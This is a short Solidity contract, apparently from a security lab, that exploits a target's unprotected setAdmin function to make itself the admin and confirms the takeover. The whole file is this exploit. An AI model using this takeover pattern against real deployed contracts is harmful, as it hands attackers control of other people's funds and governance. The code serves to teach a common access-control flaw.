// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IUnprotectedAdminTarget {
    function setAdmin(address newAdmin) external;
    function admin() external view returns (address);
}

/// @notice Demonstrates takeover of the lab's permissionless setAdmin function.
contract AccessControlAttacker {
    function seize(address target) external {
        IUnprotectedAdminTarget lab = IUnprotectedAdminTarget(target);
        lab.setAdmin(address(this));
        require(lab.admin() == address(this), "admin takeover failed");
    }
}
